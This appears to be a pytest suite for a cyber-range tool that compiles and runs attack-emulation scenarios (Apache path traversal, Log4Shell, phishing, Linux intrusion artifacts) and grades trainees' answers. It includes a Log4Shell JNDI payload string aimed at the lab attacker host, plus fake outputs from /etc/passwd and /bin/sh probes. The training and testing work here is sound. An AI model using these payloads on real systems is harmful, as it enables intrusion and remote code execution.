"""Scenarios: format, seeding, binding, compiled shell, the runner, grading and the API."""

from __future__ import annotations

import subprocess
import time
from pathlib import Path
from typing import Any

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient
from labforge_schema import LabConfig

from labforge_core.api.routers import scenarios as scenarios_router
from labforge_core.scenarios import ScenarioError, compile_scenario, get_scenarios, runner
from labforge_core.scenarios.compile import bind_slots, grade, seed_values
from labforge_core.scenarios.model import ScenarioSpec, parse_offset
from tests.shell_helpers import needs_posix, needs_posix_sh, run_sh


def _node(nid: str, ntype: str, host: str, ip: str, *, os: str = "ubuntu_2204", packs=None, cves=None) -> dict:
    return {
        "id": nid, "type": ntype, "label": host, "position": {"x": 0, "y": 0},
        "config": {"os": os, "ip": ip, "hostname": host,
                   "credentials": {"username": "labuser", "password": "LabPass123!"},
                   "packs": packs or [], "cves": cves or []},
    }


def _lab(*nodes: dict, provider: str = "docker") -> LabConfig:
    return LabConfig.model_validate({"name": "Demo Lab", "network_cidr": "10.77.0.0/24",
                                     "provider": provider, "nodes": list(nodes), "edges": []})


FULL_LAB = _lab(
    _node("a", "attacker", "kali", "10.77.0.5", os="kali_rolling"),
    _node("w", "target", "web", "10.77.0.10", packs=[{"id": "cve-2021-41773"}]),
    _node("j", "server", "app", "10.77.0.11", cves=["CVE-2021-44228"]),
    _node("m", "server", "mail", "10.77.0.12", packs=[{"id": "lab-mail"}]),
)


def _spec(**over: Any) -> ScenarioSpec:
    base: dict[str, Any] = {
        "id": "t", "title": "T",
        "slots": {"box": {"os_family": "linux"}},
        "params": {"word": {"type": "word"}},
        "steps": [{"at": "+0", "name": "s", "host": "box", "do": "exec", "with": {"command": "echo {{ word }}"}}],
    }
    base.update(over)
    return ScenarioSpec.model_validate(base)


# ------------------------------------------------------------------ library


@needs_posix_sh
def test_every_bundled_scenario_loads_and_compiles():
    reg = get_scenarios()
    assert reg.errors == {}
    assert len(reg.scenarios) >= 4
    for spec in reg.all():
        compiled = compile_scenario(spec, FULL_LAB, seed=7)
        assert compiled.steps and all(q.answer for q in compiled.questions), spec.id
        for step in compiled.steps:
            if step.script:
                proc = run_sh(["sh", "-n"], step.script)
                assert proc.returncode == 0, f"{spec.id} step {step.name}: {proc.stderr}"


def test_answers_match_their_own_accept_patterns():
    # The expected answer must always be accepted: catches broken regex escaping in the YAML.
    for spec in get_scenarios().all():
        compiled = compile_scenario(spec, FULL_LAB, seed=3)
        questions = [q.__dict__ | {"accept": list(q.accept)} for q in compiled.questions]
        result = grade(questions, {q.id: q.answer for q in compiled.questions})
        assert result["score"] == result["total"], (spec.id, result)


# ------------------------------------------------------------------ format


def test_time_offsets():
    assert parse_offset("+0") == 0
    assert parse_offset("+90") == 90
    assert parse_offset("+2m30s") == 150
    assert parse_offset("1h") == 3600
    with pytest.raises(ValueError):
        parse_offset("soon")


def test_spec_rejects_bad_references_and_order():
    with pytest.raises(ValueError, match="unknown slot"):
        _spec(steps=[{"at": "+0", "name": "s", "host": "nope", "do": "exec", "with": {"command": "x"}}])
    with pytest.raises(ValueError, match="time order"):
        _spec(steps=[
            {"at": "+1m", "name": "a", "host": "box", "do": "exec", "with": {"command": "x"}},
            {"at": "+0", "name": "b", "host": "box", "do": "exec", "with": {"command": "x"}},
        ])
    with pytest.raises(ValueError, match=r"needs with\.command"):
        _spec(steps=[{"at": "+0", "name": "s", "host": "box", "do": "exec", "with": {}}])
    with pytest.raises(ValueError, match="reserved"):
        _spec(params={"lab": {"type": "word"}})


# ------------------------------------------------------------------ seeding and binding


def test_seeded_values_are_stable_and_differ_between_seeds():
    spec = get_scenarios().get("linux-intrusion-artifacts")
    assert seed_values(spec, 11) == seed_values(spec, 11)
    assert seed_values(spec, 11) != seed_values(spec, 12)
    a = compile_scenario(spec, FULL_LAB, 11)
    b = compile_scenario(spec, FULL_LAB, 11)
    assert a == b


def test_test_ip_params_are_documentation_addresses():
    spec = _spec(params={"ip": {"type": "test_ip"}})
    for seed in range(50):
        ip = seed_values(spec, seed)["ip"]
        assert ip.rsplit(".", 1)[0] in ("192.0.2", "198.51.100", "203.0.113")


def test_slots_bind_by_pack_type_and_override():
    spec = get_scenarios().get("apache-path-traversal")
    bound = bind_slots(spec, FULL_LAB)
    assert bound["web"].config.hostname == "web" and bound["attacker"].config.hostname == "kali"
    # The CVE pack extends apache-httpd, so a slot asking for the product matches it too.
    spec2 = _spec(slots={"box": {"pack": "apache-httpd"}})
    assert bind_slots(spec2, FULL_LAB)["box"].config.hostname == "web"
    with pytest.raises(ScenarioError, match="does not run pack cve-2021-41773"):
        bind_slots(spec, FULL_LAB, {"web": "app"})
    with pytest.raises(ScenarioError, match="no machine named"):
        bind_slots(spec, FULL_LAB, {"web": "ghost"})
    lab = _lab(_node("w", "target", "web", "10.77.0.10", packs=[{"id": "cve-2021-41773"}]))
    with pytest.raises(ScenarioError, match="attacker: no free machine"):
        bind_slots(spec, lab)


def test_a_cve_resolved_pack_fills_a_pack_slot():
    spec = get_scenarios().get("log4shell-callback")
    assert bind_slots(spec, FULL_LAB)["app"].config.hostname == "app"


def test_windows_machines_cannot_run_steps_yet():
    spec = _spec(slots={"box": {}})
    lab = _lab(_node("w", "workstation", "ws01", "10.77.0.20", os="windows_10"), provider="virtualbox")
    with pytest.raises(ScenarioError, match="runs Windows"):
        compile_scenario(spec, lab, 1)


# ------------------------------------------------------------------ compiled shell


def test_http_step_quotes_shell_metacharacters():
    compiled = compile_scenario(get_scenarios().get("log4shell-callback"), FULL_LAB, 5)
    probe = next(s for s in compiled.steps if s.action == "http")
    assert probe.script is not None
    assert "-A '${jndi:ldap://10.77.0.5:" in probe.script  # single-quoted: the shell does not expand it


@needs_posix
def test_write_file_and_wait_for_scripts_run(tmp_path):
    target = tmp_path / "deep" / "dir" / "f.txt"
    spec = _spec(steps=[
        {"at": "+0", "name": "w", "host": "box", "do": "write_file",
         "with": {"path": str(target), "content": "it's {{ word }} $HOME `x`\n", "mode": "0600"}},
        {"at": "+1", "name": "ok", "host": "box", "do": "wait_for", "timeout": 3, "with": {"command": "true", "interval": 1}},
        {"at": "+2", "name": "never", "host": "box", "do": "wait_for", "timeout": 1, "with": {"command": "false", "interval": 1}},
    ])
    lab = _lab(_node("b", "server", "box", "10.77.0.9"))
    compiled = compile_scenario(spec, lab, 9)
    word = compiled.values["word"]
    w, ok, never = compiled.steps
    assert subprocess.run(["sh", "-c", w.script], check=False).returncode == 0
    assert target.read_text() == f"it's {word} $HOME `x`\n"
    assert oct(target.stat().st_mode & 0o777) == "0o600"
    assert subprocess.run(["sh", "-c", ok.script], check=False).returncode == 0
    assert subprocess.run(["sh", "-c", never.script], capture_output=True, check=False).returncode == 1


def test_send_mail_builds_a_message_for_the_mail_slot():
    compiled = compile_scenario(get_scenarios().get("phishing-delivery"), FULL_LAB, 2)
    first = compiled.steps[0]
    assert first.host == "kali" and "smtp://10.77.0.12:1025" in (first.script or "")
    assert "@demo-lab.lab" in first.detail


# ------------------------------------------------------------------ runner


def _fake_exec(outputs: dict[str, tuple[int, str]]):
    calls: list[tuple[str, str]] = []

    def run(workspace, host, script, use_docker, timeout):
        calls.append((host, script))
        for needle, (rc, out) in outputs.items():
            if needle in script:
                return subprocess.CompletedProcess([], rc, out, "")
        return subprocess.CompletedProcess([], 0, "ok\n", "")

    return run, calls


def _wait(workspace: Path, timeout: float = 5.0) -> dict:
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        st = runner.read_state(workspace)
        if st and st["status"] != "running":
            return st
        time.sleep(0.02)
    raise AssertionError("run did not finish")


def test_runner_runs_every_step_and_records_injects(tmp_path):
    compiled = compile_scenario(get_scenarios().get("apache-path-traversal"), FULL_LAB, 4)
    run, calls = _fake_exec({"etc/passwd": (0, "200\nroot:x:0:0"), "bin/sh": (0, "200\nuid=1(daemon)")})
    started = runner.start_run(tmp_path, compiled, use_docker=True, time_scale=0, executor=run)
    assert started["status"] == "running"
    assert "answer" not in str(started)  # participants' view has no answer key
    st = _wait(tmp_path)
    assert st["status"] == "done", st
    assert [r["status"] for r in st["results"]] == ["ok"] * len(compiled.steps)
    assert len(st["injects"]) == 1 and "cgi-bin" in st["injects"][0]["text"]
    assert {h for h, _ in calls} == {"kali"}


def test_runner_stops_at_a_failed_step_unless_told_to_continue(tmp_path):
    compiled = compile_scenario(get_scenarios().get("apache-path-traversal"), FULL_LAB, 4)
    run, _ = _fake_exec({"etc/passwd": (0, "403\nForbidden")})  # expect_regex root: not met
    runner.start_run(tmp_path, compiled, use_docker=True, time_scale=0, executor=run)
    st = _wait(tmp_path)
    assert st["status"] == "failed" and "does not match" in st["error"]
    assert [r["status"] for r in st["results"]][:3] == ["ok", "failed", "skipped"]


def test_runner_can_be_stopped_and_refuses_a_second_run(tmp_path):
    spec = _spec(steps=[
        {"at": "+0", "name": "a", "host": "box", "do": "exec", "with": {"command": "x"}},
        {"at": "+10m", "name": "b", "host": "box", "do": "exec", "with": {"command": "y"}},
    ])
    compiled = compile_scenario(spec, _lab(_node("b", "server", "box", "10.77.0.9")), 1)
    run, _ = _fake_exec({})
    runner.start_run(tmp_path, compiled, use_docker=True, time_scale=1, executor=run)
    with pytest.raises(runner.ScenarioBusy):
        runner.start_run(tmp_path, compiled, use_docker=True, executor=run)
    st = runner.stop_run(tmp_path)
    assert st is not None and st["status"] == "stopped"
    assert [r["status"] for r in st["results"]] == ["ok", "skipped"]


def test_a_run_without_its_thread_reads_as_interrupted(tmp_path):
    (tmp_path / runner.STATE_FILE).write_text('{"status": "running", "results": []}')
    assert runner.read_state(tmp_path)["status"] == "interrupted"


def test_debrief_and_grading(tmp_path):
    compiled = compile_scenario(get_scenarios().get("linux-intrusion-artifacts"), FULL_LAB, 21)
    run, _ = _fake_exec({"id ": (0, "uid=1001")})
    runner.start_run(tmp_path, compiled, use_docker=True, time_scale=0, executor=run)
    _wait(tmp_path)
    data = runner.debrief(tmp_path)
    assert data is not None and data["values"] == compiled.values
    assert data["timeline"][1]["technique"] == "T1136.001"
    md = runner.debrief_markdown(data)
    assert compiled.values["backdoor_user"] in md and "| 2 |" in md
    v = compiled.values
    result = runner.grade_answers(tmp_path, {
        "backdoor_user": v["backdoor_user"].upper(),           # case does not matter
        "archive": f"/var/tmp/{v['tool_dir']}/{v['archive']}.tgz",  # accepted alternative
        "exfil": f"{v['exfil_ip']} port {v['exfil_port']}",
        "history": "/var/log/audit/audit.log",
        "cron_file": "/etc/crontab",                            # wrong
    })
    assert result is not None
    marks = {q["id"]: q["correct"] for q in result["questions"]}
    assert marks == {"backdoor_user": True, "tool_path": False, "cron_file": False, "ssh_key": False,
                     "archive": True, "exfil": True, "history": True}
    assert result["score"] == 2 + 1 + 2 + 1


# ------------------------------------------------------------------ API


class _Lab:
    def __init__(self, workspace: Path, status: str = "running"):
        self.workspace_path = str(workspace)
        self.status = status
        self.provider = "docker"


@pytest.fixture
def api(tmp_path, monkeypatch):
    (tmp_path / "topology.json").write_text(FULL_LAB.model_dump_json())
    lab = _Lab(tmp_path)
    monkeypatch.setattr(scenarios_router, "_lookup_lab", lambda lab_id: lab)
    started: list[Any] = []

    def fake_start(workspace, compiled, *, use_docker, time_scale, options=None):
        started.append(compiled)
        return {"status": "running", **compiled.public()}

    monkeypatch.setattr(runner, "start_run", fake_start)
    app = FastAPI()
    app.include_router(scenarios_router.router, prefix="/api/v1")
    return TestClient(app), lab, started


def test_api_catalog(api):
    client, _, _ = api
    body = client.get("/api/v1/scenarios").json()
    ids = [s["id"] for s in body["scenarios"]]
    assert "apache-path-traversal" in ids and body["invalid"] == {}
    one = client.get("/api/v1/scenarios/phishing-delivery").json()
    assert one["timeline"][0]["action"] == "send_mail"
    assert client.get("/api/v1/scenarios/nope").status_code == 404


def test_api_preview_and_start(api):
    client, lab, started = api
    r = client.post("/api/v1/labs/1/scenario/preview", json={"scenario": "apache-path-traversal", "seed": 5})
    assert r.status_code == 200
    assert r.json()["hosts"]["web"]["hostname"] == "web"
    assert "answer" not in r.text
    bad = client.post("/api/v1/labs/1/scenario/preview",
                      json={"scenario": "apache-path-traversal", "bindings": {"web": "app"}})
    assert bad.status_code == 422 and bad.json()["detail"]["problems"]
    r = client.post("/api/v1/labs/1/scenario/start", json={"scenario": "phishing-delivery", "time_scale": 0.1})
    assert r.status_code == 200 and started[0].seed > 0  # a seed is picked and kept when none is given
    lab.status = "stopped"
    r = client.post("/api/v1/labs/1/scenario/start", json={"scenario": "phishing-delivery"})
    assert r.status_code == 409


# ------------------------------------------------------------------ pause, skip, retry, noise, clock


def _two_step_lab(gap: str = "+10m"):
    spec = _spec(steps=[
        {"at": "+0", "name": "a", "host": "box", "do": "exec", "with": {"command": "x"}},
        {"at": gap, "name": "b", "host": "box", "do": "exec", "with": {"command": "y"}},
    ])
    return compile_scenario(spec, _lab(_node("b", "server", "box", "10.77.0.9")), 1)


def _until(workspace: Path, pred, timeout: float = 5.0) -> dict:
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        st = runner.read_state(workspace)
        if st and pred(st):
            return st
        time.sleep(0.02)
    raise AssertionError(f"condition not met: {runner.read_state(workspace)}")


def test_pause_holds_the_timeline_and_skip_runs_the_next_step_now(tmp_path):
    compiled = _two_step_lab("+10m")
    run, calls = _fake_exec({})
    runner.start_run(tmp_path, compiled, use_docker=True, time_scale=1, executor=run)
    _until(tmp_path, lambda s: s["results"][0]["status"] == "ok")
    assert runner.control_run(tmp_path, "pause")["status"] in ("paused", "running")
    st = _until(tmp_path, lambda s: s["status"] == "paused")
    assert st["paused_reason"] == "user"
    runner.control_run(tmp_path, "resume")
    _until(tmp_path, lambda s: s["status"] == "running")
    runner.control_run(tmp_path, "skip")  # the 10-minute wait ends now
    st = _until(tmp_path, lambda s: s["status"] == "done")
    assert [r["status"] for r in st["results"]] == ["ok", "ok"] and len(calls) == 2


def test_pause_on_fail_waits_for_a_retry_or_a_skip(tmp_path):
    compiled = _two_step_lab("+0")
    outputs = {"x": (1, "boom")}
    run, _ = _fake_exec(outputs)
    runner.start_run(tmp_path, compiled, use_docker=True, time_scale=0, executor=run,
                     options=runner.RunOptions(pause_on_fail=True))
    st = _until(tmp_path, lambda s: s["status"] == "paused")
    assert st["paused_reason"] == "step_failed" and "failed" in st["error"]
    assert st["results"][0]["status"] == "failed" and st["results"][1]["status"] == "pending"
    outputs.clear()  # the machine is fixed: the retry passes
    runner.control_run(tmp_path, "retry")
    st = _until(tmp_path, lambda s: s["status"] == "done")
    assert [r["status"] for r in st["results"]] == ["ok", "ok"] and st["results"][0]["attempts"] == 2


def test_pause_on_fail_skip_moves_on_and_retry_needs_a_failure(tmp_path):
    compiled = _two_step_lab("+0")
    run, _ = _fake_exec({"x": (1, "boom")})
    runner.start_run(tmp_path, compiled, use_docker=True, time_scale=0, executor=run,
                     options=runner.RunOptions(pause_on_fail=True))
    _until(tmp_path, lambda s: s["status"] == "paused")
    runner.control_run(tmp_path, "skip")
    st = _until(tmp_path, lambda s: s["status"] == "done")
    assert [r["status"] for r in st["results"]] == ["failed", "ok"]
    with pytest.raises(runner.ScenarioBusy):
        runner.control_run(tmp_path, "retry")  # nothing is running any more


def test_lab_time_sets_each_machine_clock_and_noise_runs_until_the_end(tmp_path, monkeypatch):
    monkeypatch.setattr(runner, "_NOISE_EVERY", {"low": 0.02, "medium": 0.02, "high": 0.02})
    compiled = _two_step_lab("+1s")
    run, calls = _fake_exec({})
    runner.start_run(tmp_path, compiled, use_docker=False, time_scale=1, executor=run,
                     options=runner.RunOptions(noise="medium", lab_time="2026-03-03T09:14:00+00:00"))
    st = _until(tmp_path, lambda s: s["status"] == "done", timeout=10)
    scripts = [s for _, s in calls]
    assert any("date -u -s @1772529240" in s for s in scripts)  # 2026-03-03 09:14 UTC
    assert any("Clock on box set" in n for n in st["notes"])
    assert any("labforge-noise" in s for s in scripts)


def test_a_bad_lab_time_is_noted_not_fatal(tmp_path):
    run, _ = _fake_exec({})
    runner.start_run(tmp_path, _two_step_lab("+0"), use_docker=False, time_scale=0, executor=run,
                     options=runner.RunOptions(lab_time="not a time"))
    st = _until(tmp_path, lambda s: s["status"] == "done")
    assert any("not understood" in n for n in st["notes"])


def test_grading_keeps_answers_with_times_and_the_debrief_scores_them(tmp_path):
    compiled = compile_scenario(get_scenarios().get("linux-intrusion-artifacts"), FULL_LAB, 21)
    run, _ = _fake_exec({"id ": (0, "uid=1001")})
    runner.start_run(tmp_path, compiled, use_docker=True, time_scale=0, executor=run)
    _wait(tmp_path)
    v = compiled.values
    first = runner.grade_answers(tmp_path, {"backdoor_user": v["backdoor_user"], "cron_file": "/etc/crontab"})
    rows = {q["id"]: q for q in first["questions"]}
    assert rows["backdoor_user"]["at"] and rows["backdoor_user"]["hint"] == ""
    assert rows["cron_file"]["correct"] is False and rows["history"]["at"] is None
    data = runner.debrief(tmp_path)
    by_id = {a["id"]: a for a in data["answers"]}
    assert by_id["backdoor_user"]["correct"] and by_id["cron_file"]["given"] == "/etc/crontab"
    assert data["score"] == 2 and data["total"] > 2 and data["duration_seconds"] is not None
    assert "What the team answered" in runner.debrief_markdown(data)


def test_api_controls_and_options(api, tmp_path):
    client, lab, _ = api
    lab.provider = "docker"
    r = client.post("/api/v1/labs/1/scenario/start",
                    json={"scenario": "phishing-delivery", "lab_time": "2026-03-03T09:14"})
    assert r.status_code == 422 and r.json()["detail"]["code"] == "lab_time_needs_vms"
    assert client.post("/api/v1/labs/1/scenario/start",
                       json={"scenario": "phishing-delivery", "lab_time": "tomorrow"}).status_code == 422
    assert client.post("/api/v1/labs/1/scenario/start",
                       json={"scenario": "phishing-delivery", "noise": "loud"}).status_code == 422
    lab.provider = "virtualbox"
    ok = client.post("/api/v1/labs/1/scenario/start",
                     json={"scenario": "phishing-delivery", "noise": "low", "pause_on_fail": True,
                           "lab_time": "2026-03-03T09:14"})
    assert ok.status_code == 200
    assert client.post("/api/v1/labs/1/scenario/pause").status_code == 409  # nothing is running in the fake
    assert client.post("/api/v1/labs/1/scenario/dance").status_code in (404, 405, 422)
    prev = client.post("/api/v1/labs/1/scenario/preview", json={"scenario": "apache-path-traversal", "seed": 5}).json()
    assert {s["name"] for s in prev["seeded"]} >= {"marker", "token"} and all(s["value"] for s in prev["seeded"])


# ------------------------------------------------------------------ library: cards, drawer, import, fit

_GOOD_YAML = """
id: my-lab-scenario
title: My lab scenario
difficulty: intro
tags: [emulation-plan]
slots:
  box: {types: [server]}
steps:
  - at: "+0"
    name: Looks around
    host: box
    do: exec
    technique: T1082
    with: {command: "uname -a"}
  - at: "+1m"
    name: Leaves a harmless decoy
    host: box
    do: decoy
    with: {path: /tmp/backup_old.zip, content: "decoy"}
"""


@pytest.fixture
def library(tmp_path, monkeypatch):
    from sqlalchemy.pool import StaticPool
    from sqlmodel import Session, SQLModel, create_engine

    from labforge_core.models import Lab, get_session
    from labforge_core.scenarios import reload_scenarios

    monkeypatch.setenv("LABFORGE_CONFIG_DIR", str(tmp_path / "config"))
    reload_scenarios()
    engine = create_engine("sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool)
    SQLModel.metadata.create_all(engine)
    full = tmp_path / "full"
    full.mkdir()
    (full / "topology.json").write_text(FULL_LAB.model_dump_json())
    empty = tmp_path / "empty"
    empty.mkdir()
    (empty / "topology.json").write_text(_lab(_node("w", "workstation", "ws01", "10.77.0.5")).model_dump_json())
    with Session(engine) as s:
        s.add(Lab(topology_slug="full", name="Full lab", provider="docker", status="running", workspace_path=str(full)))
        s.add(Lab(topology_slug="small", name="Small lab", provider="docker", status="stopped", workspace_path=str(empty)))
        s.add(Lab(topology_slug="new", name="New lab", provider="docker", status="pending"))
        s.commit()

    def session():
        with Session(engine) as s:
            yield s

    app = FastAPI()
    app.include_router(scenarios_router.router, prefix="/api/v1")
    app.dependency_overrides[get_session] = session
    yield TestClient(app)
    monkeypatch.undo()
    reload_scenarios()


def test_cards_carry_tactics_cves_needs_and_source(library):
    rows = {r["id"]: r for r in library.get("/api/v1/scenarios").json()["scenarios"]}
    apache = rows["apache-path-traversal"]
    assert apache["tactics"][0] == "recon" and "initial" in apache["tactics"]
    assert apache["cves"] == ["CVE-2021-41773"] and apache["source"] == "bundled"
    assert {n["slot"]: n["text"] for n in apache["needs"]}["web"] == "cve-2021-41773"


def test_drawer_detail_lists_steps_questions_slots_and_seeded_values(library):
    d = library.get("/api/v1/scenarios/apache-path-traversal").json()
    assert d["step_list"][1]["command"].startswith("http://") and d["step_list"][1]["tactic"] == "initial"
    assert d["question_list"] and "answer" in d["question_list"][0]
    assert {s["slot"] for s in d["slot_list"]} == {"attacker", "web"}
    assert {p["name"] for p in d["param_list"]} >= {"marker", "token"}


def test_blocks_come_from_the_step_types_the_format_has(library):
    ids = {b["id"] for b in library.get("/api/v1/scenarios/blocks").json()["blocks"]}
    assert {"exec", "http", "write_file", "decoy", "wait_for", "question"} <= ids


def test_import_checks_then_keeps_a_scenario_and_it_can_be_removed(library):
    dry = library.post("/api/v1/scenarios/import", json={"yaml": _GOOD_YAML, "dry_run": True}).json()
    assert dry["saved"] is False and dry["scenario"]["tactics"] == ["disc"]
    assert "my-lab-scenario" not in {r["id"] for r in library.get("/api/v1/scenarios").json()["scenarios"]}
    kept = library.post("/api/v1/scenarios/import", json={"yaml": _GOOD_YAML}).json()
    assert kept["saved"] is True and kept["replaces"] is False
    rows = {r["id"]: r for r in library.get("/api/v1/scenarios").json()["scenarios"]}
    assert rows["my-lab-scenario"]["source"] == "imported" and "emulation-plan" in rows["my-lab-scenario"]["tags"]
    assert library.post("/api/v1/scenarios/import", json={"yaml": _GOOD_YAML}).json()["replaces"] is True
    assert library.delete("/api/v1/scenarios/my-lab-scenario").status_code == 204
    assert library.delete("/api/v1/scenarios/apache-path-traversal").status_code == 409
    assert library.delete("/api/v1/scenarios/nope-nope").status_code == 404


def test_import_rejects_bad_files_and_bundled_ids(library):
    assert library.post("/api/v1/scenarios/import", json={"yaml": "a: [1"}).json()["detail"]["code"] == "bad_yaml"
    bad = library.post("/api/v1/scenarios/import", json={"yaml": "id: x-y\ntitle: t\nslots: {}\nsteps: []"})
    assert bad.status_code == 422 and bad.json()["detail"]["problems"]
    clash = _GOOD_YAML.replace("my-lab-scenario", "apache-path-traversal")
    r = library.post("/api/v1/scenarios/import", json={"yaml": clash})
    assert r.status_code == 409 and r.json()["detail"]["code"] == "bundled_id"


def test_decoy_steps_compile_as_harmless_file_writes(library):
    import yaml as _yaml

    spec = ScenarioSpec.model_validate(_yaml.safe_load(_GOOD_YAML))
    compiled = compile_scenario(spec, FULL_LAB, 3)
    decoy = compiled.steps[1]
    assert decoy.action == "decoy" and "harmless" in decoy.detail and "backup_old.zip" in decoy.script


def test_fit_tells_each_lab_whether_the_parts_can_be_filled(library):
    rows = {r["name"]: r for r in library.get("/api/v1/scenarios/apache-path-traversal/fit").json()["labs"]}
    assert rows["Full lab"]["fit"] == "ok" and "kali" in rows["Full lab"]["hosts"]
    assert rows["Small lab"]["fit"] == "missing" and "attacker" in rows["Small lab"]["message"]
    assert rows["New lab"]["fit"] == "none"
    assert library.get("/api/v1/scenarios/nope/fit").status_code == 404
